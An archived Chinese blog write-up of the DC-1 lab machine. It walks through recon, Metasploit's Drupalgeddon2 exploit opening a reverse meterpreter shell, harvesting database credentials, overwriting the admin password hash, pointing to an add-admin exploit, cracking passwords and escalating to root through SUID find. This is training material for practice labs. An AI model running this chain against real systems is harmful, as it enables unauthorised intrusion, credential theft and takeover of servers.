---
title: DC-1靶场练习
author: xyaxxya
blog_name: Yiyi
blog_url: https://xyaxxya.github.io/
source_url: https://xyaxxya.github.io/posts/60396.html
published_at: '2024-03-03'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags:
- 内网渗透
- nmap
- shell
- 提权
- msf
- drupal
- mysql
- hydra
- john
summary: arp扫描 nmap 看样子是个 Drupal 站点 111/tcp：开放的 rpcbind 服务 ssh爆破 无果 访问80端口 msf搜索漏洞 连接成功 寻找flag 翻译： Drupal 的配置文件主要包括 settings.php
  和 sites/default/se…
license: 版权归原作者所有
content_hash: sha256:de55a1036eaf134b60c88d1cc12acd8573885239fc35574c971aa6f1d9a071d9
---

> **原文标题**：DC-1靶场练习
> **作者 / 博客**：xyaxxya（[Yiyi](https://xyaxxya.github.io/)）
> **原文链接**：<https://xyaxxya.github.io/posts/60396.html>
> **发布日期**：2024-03-03 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## arp扫描[#](#arp%E6%89%AB%E6%8F%8F)

text复制

```
arp-scan -l
```

![](./images/01.webp)

## nmap[#](#nmap)

text复制

```
 nmap -sS -sV -A -n 192.168.100.31
```

看样子是个 Drupal 站点

> 111/tcp：开放的 rpcbind 服务

![](./images/02.webp)

## ssh爆破[#](#ssh%E7%88%86%E7%A0%B4)

text复制

```
nmap --script=ssh-brute 192.168.100.31
```

无果

![](./images/03.webp)

## 访问80端口[#](#%E8%AE%BF%E9%97%AE80%E7%AB%AF%E5%8F%A3)

![](./images/04.webp)

![](./images/05.webp)

## msf搜索漏洞[#](#msf%E6%90%9C%E7%B4%A2%E6%BC%8F%E6%B4%9E)

![](./images/06.webp)

text复制

```
msf6 > use 1
[*] No payload configured, defaulting to php/meterpreter/reverse_tcp
msf6 exploit(unix/webapp/drupal_drupalgeddon2) > info

       Name: Drupal Drupalgeddon 2 Forms API Property Injection
     Module: exploit/unix/webapp/drupal_drupalgeddon2
   Platform: PHP, Unix, Linux
       Arch: php, cmd, x86, x64
 Privileged: No
    License: Metasploit Framework License (BSD)
       Rank: Excellent
  Disclosed: 2018-03-28

Provided by:
  Jasper Mattsson
  a2u
  Nixawk
  FireFart
  wvu <wvu@metasploit.com>

Module stability:
 crash-safe

Available targets:
      Id  Name
      --  ----
  =>  0   Automatic (PHP In-Memory)
      1   Automatic (PHP Dropper)
      2   Automatic (Unix In-Memory)
      3   Automatic (Linux Dropper)
      4   Drupal 7.x (PHP In-Memory)
      5   Drupal 7.x (PHP Dropper)
      6   Drupal 7.x (Unix In-Memory)
      7   Drupal 7.x (Linux Dropper)
      8   Drupal 8.x (PHP In-Memory)
      9   Drupal 8.x (PHP Dropper)
      10  Drupal 8.x (Unix In-Memory)
      11  Drupal 8.x (Linux Dropper)

Check supported:
  Yes

Basic options:
  Name         Current Setting  Required  Description
  ----         ---------------  --------  -----------
  DUMP_OUTPUT  false            no        Dump payload command output
  PHP_FUNC     passthru         yes       PHP function to execute
  Proxies                       no        A proxy chain of format type:host:port[,type:host:port][..
                                          .]
  RHOSTS                        yes       The target host(s), see https://docs.metasploit.com/docs/u
                                          sing-metasploit/basics/using-metasploit.html
  RPORT        80               yes       The target port (TCP)
  SSL          false            no        Negotiate SSL/TLS for outgoing connections
  TARGETURI    /                yes       Path to Drupal install
  VHOST                         no        HTTP server virtual host

Payload information:
  Avoid: 3 characters

Description:
  This module exploits a Drupal property injection in the Forms API.

  Drupal 6.x, < 7.58, 8.2.x, < 8.3.9, < 8.4.6, and < 8.5.1 are vulnerable.

References:
  https://nvd.nist.gov/vuln/detail/CVE-2018-7600
  https://www.drupal.org/sa-core-2018-002
  https://greysec.net/showthread.php?tid=2912
  https://research.checkpoint.com/uncovering-drupalgeddon-2/
  https://github.com/a2u/CVE-2018-7600
  https://github.com/nixawk/labs/issues/19
  https://github.com/FireFart/CVE-2018-7600

Also known as:
  SA-CORE-2018-002
  Drupalgeddon 2

View the full module info with the info -d command.

msf6 exploit(unix/webapp/drupal_drupalgeddon2) > set RHOSTS 192.168.100.31
RHOSTS => 192.168.100.31
msf6 exploit(unix/webapp/drupal_drupalgeddon2) > run

[*] Started reverse TCP handler on 192.168.100.251:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated.
[*] Sending stage (39927 bytes) to 192.168.100.31
[*] Meterpreter session 1 opened (192.168.100.251:4444 -> 192.168.100.31:52398) at 2024-03-03 16:49:50 +0800
```

连接成功

![](./images/07.webp)

## 寻找flag[#](#%E5%AF%BB%E6%89%BEflag)

text复制

```
shell
ls
```

![](./images/08.webp)

翻译：

text复制

```
每一个好的CMS都需要一个配置文件--你也一样。
```

Drupal 的配置文件主要包括 `settings.php` 和 `sites/default/settings.php`。

![](./images/09.webp)

翻译：

text复制

```
暴力破解和字典攻击并非是获取访问权限的唯一途径（而且你肯定需要访问权限）。
利用这些凭据，你能做什么？
```

text复制

```
$databases = array (
  'default' =>
  array (
    'default' =>
    array (
      'database' => 'drupaldb',
      'username' => 'dbuser',
      'password' => 'R0ck3t',
      'host' => 'localhost',
      'port' => '',
      'driver' => 'mysql',
      'prefix' => '',
    ),
  ),
);
```

## python写交互shell[#](#python%E5%86%99%E4%BA%A4%E4%BA%92shell)

text复制

```
python -c 'import pty; pty.spawn("/bin/bash")'
www-data@DC-1:/var/www$
```

![](./images/10.webp)

## 登录数据库[#](#%E7%99%BB%E5%BD%95%E6%95%B0%E6%8D%AE%E5%BA%93)

使用前面的账号`dbuser`密码`R0ck3t`登录

text复制

```
mysql -udbuser -pR0ck3t
```

![](./images/11.webp)

text复制

```
|   1 | admin | $S$DvQI6Y600iNeXRIeEMF94Y6FvN8nujJcEDTCP9nS5.i38jnEKuDR
|   2 | Fred  | $S$DWGrxef6.D0cwB5Ts.GlnLw15chRRWH2s1R3QBwC0EkvBQ/9TCGg
```

## 修改密码[#](#%E4%BF%AE%E6%94%B9%E5%AF%86%E7%A0%81)

### 法一：修改admin密码[#](#%E6%B3%95%E4%B8%80%E4%BF%AE%E6%94%B9admin%E5%AF%86%E7%A0%81)

加密脚本

text复制

```
cat /var/www/scripts/password-hash.sh
```

加密123456

text复制

```
php /path/to/password-hash.php "123456"
```

修改admin密码

text复制

```
mysql> use drupaldb;
use drupaldb;
Database changed
mysql> update users set pass = "$S$D1UQvb3x7lKoCSX6S9K.r.wB202Lsa/r7fkOj7CelJsSEMFDJjGv" where name = 'admin';
<K.r.wB202Lsa/r7fkOj7CelJsSEMFDJjGv" where name = 'admin';
Query OK, 1 row affected (0.00 sec)
Rows matched: 1  Changed: 1  Warnings: 0
```

刷新登录

![](./images/12.webp)

### 法二：添加admin权限用户[#](#%E6%B3%95%E4%BA%8C%E6%B7%BB%E5%8A%A0admin%E6%9D%83%E9%99%90%E7%94%A8%E6%88%B7)

text复制

```
┌──(root㉿kali)-[~/Desktop]
└─# msfconsole

     ,           ,
    /             \
   ((__---,,,---__))
      (_) O O (_)_________
         \ _ /            |\
          o_o \   M S F   | \
               \   _____  |  *
                |||   WW|||
                |||     |||

       =[ metasploit v6.3.19-dev                          ]
+ -- --=[ 2318 exploits - 1215 auxiliary - 412 post       ]
+ -- --=[ 1234 payloads - 46 encoders - 11 nops           ]
+ -- --=[ 9 evasion                                       ]

Metasploit tip: View missing module options with show
missing
Metasploit Documentation: https://docs.metasploit.com/

msf6 > searchsploit drupal
[*] exec: searchsploit drupal

-------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                      |  Path
-------------------------------------------------------------------- ---------------------------------
Drupal 4.0 - News Message HTML Injection                            | php/webapps/21863.txt
Drupal 4.1/4.2 - Cross-Site Scripting                               | php/webapps/22940.txt
Drupal 4.5.3 < 4.6.1 - Comments PHP Injection                       | php/webapps/1088.pl
Drupal 4.7 - 'Attachment mod_mime' Remote Command Execution         | php/webapps/1821.php
Drupal 4.x - URL-Encoded Input HTML Injection                       | php/webapps/27020.txt
Drupal 5.2 - PHP Zend Hash ation Vector                             | php/webapps/4510.txt
Drupal 5.21/6.16 - Denial of Service                                | php/dos/10826.sh
Drupal 6.15 - Multiple Persistent Cross-Site Scripting Vulnerabilit | php/webapps/11060.txt
Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (Add Admin User)   | php/webapps/34992.py
Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (Admin Session)    | php/webapps/44355.php
Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (PoC) (Reset Passw | php/webapps/34984.py
Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (PoC) (Reset Passw | php/webapps/34993.php
Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (Remote Code Execu | php/webapps/35150.php
Drupal 7.12 - Multiple Vulnerabilities                              | php/webapps/18564.txt
Drupal 7.x Module Services - Remote Code Execution                  | php/webapps/41564.php
Drupal < 4.7.6 - Post Comments Remote Command Execution             | php/webapps/3313.pl
Drupal < 5.1 - Post Comments Remote Command Execution               | php/webapps/3312.pl
Drupal < 5.22/6.16 - Multiple Vulnerabilities                       | php/webapps/33706.txt
Drupal < 7.34 - Denial of Service                                   | php/dos/35415.txt
Drupal < 7.58 - 'Drupalgeddon3' (Authenticated) Remote Code (Metasp | php/webapps/44557.rb
Drupal < 7.58 - 'Drupalgeddon3' (Authenticated) Remote Code Executi | php/webapps/44542.txt
Drupal < 7.58 / < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remot | php/webapps/44449.rb
Drupal < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remote Code Ex | php/remote/44482.rb
Drupal < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remote Code Ex | php/webapps/44448.py
Drupal < 8.5.11 / < 8.6.10 - RESTful Web Services unserialize() Rem | php/remote/46510.rb
Drupal < 8.6.10 / < 8.5.11 - REST Module Remote Code Execution      | php/webapps/46452.txt
Drupal < 8.6.9 - REST Module Remote Code Execution                  | php/webapps/46459.py
Drupal avatar_uploader v7.x-1.0-beta8 - Arbitrary File Disclosure   | php/webapps/44501.txt
Drupal avatar_uploader v7.x-1.0-beta8 - Cross Site Scripting (XSS)  | php/webapps/50841.txt
Drupal Module Ajax Checklist 5.x-1.0 - Multiple SQL Injections      | php/webapps/32415.txt
Drupal Module CAPTCHA - Security Bypass                             | php/webapps/35335.html
Drupal Module CKEditor 3.0 < 3.6.2 - Persistent EventHandler Cross- | php/webapps/18389.txt
Drupal Module CKEditor < 4.1WYSIWYG (Drupal 6.x/7.x) - Persistent C | php/webapps/25493.txt
Drupal Module CODER 2.5 - Remote Command Execution (Metasploit)     | php/webapps/40149.rb
Drupal Module Coder < 7.x-1.3/7.x-2.6 - Remote Code Execution       | php/remote/40144.php
Drupal Module Cumulus 5.x-1.1/6.x-1.4 - 'tagcloud' Cross-Site Scrip | php/webapps/35397.txt
Drupal Module Drag & Drop Gallery 6.x-1.5 - 'upload.php' Arbitrary  | php/webapps/37453.php
Drupal Module Embedded Media Field/Media 6.x : Video Flotsam/Media: | php/webapps/35072.txt
Drupal Module MiniorangeSAML 8.x-2.22 - Privilege escalation        | php/webapps/50361.txt
Drupal Module RESTWS 7.x - PHP Remote Code Execution (Metasploit)   | php/remote/40130.rb
Drupal Module Sections - Cross-Site Scripting                       | php/webapps/10485.txt
Drupal Module Sections 5.x-1.2/6.x-1.2 - HTML Injection             | php/webapps/33410.txt
-------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
msf6 > searchsploit 34992.py -p
[*] exec: searchsploit 34992.py -p

  Exploit: Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (Add Admin User)
      URL: https://www.exploit-db.com/exploits/34992
     Path: /usr/share/exploitdb/exploits/php/webapps/34992.py
    Codes: CVE-2014-3704, OSVDB-113371, SA-CORE-2014-005
 Verified: True
File Type: Python script, ASCII text executable, with very long lines (340)
msf6 >
```

脚本：

<https://www.exploit-db.com/exploits/34992>

下载脚本使用即可

## #

登录后找到flag3

![](./images/13.webp)

![](./images/14.webp)

翻译

text复制

```
特殊权限将帮助找到密码，但你需要使用-exec参数来执行该命令，以了解如何获取shadow文件中的内容。
```

![](./images/15.webp)

text复制

```
Can you use this same method to find or access the flag in root?

Probably. But perhaps it's not that easy.  Or maybe it is?
```

text复制

```
你能用同样的方法找到或访问根目录中的标志吗？

可能可以。但也许并不那么简单。或许确实很简单？
```

shadow打不开

## 爆破[#](#%E7%88%86%E7%A0%B4)

![](./images/16.webp)

字典在wordlists里面

![](./images/17.webp)

## ssh连接[#](#ssh%E8%BF%9E%E6%8E%A5)

![](./images/18.webp)

里面的flag就是刚才的flag4.txt

![](./images/19.webp)

/usr/bin/find

## 提权[#](#%E6%8F%90%E6%9D%83)

text复制

```
find / -name index.php -exec "/bin/sh" \;
```

![](./images/20.webp)

可以看到提权成功，超级用户#

进入root目录

![](./images/21.webp)

![](./images/22.webp)

OVER
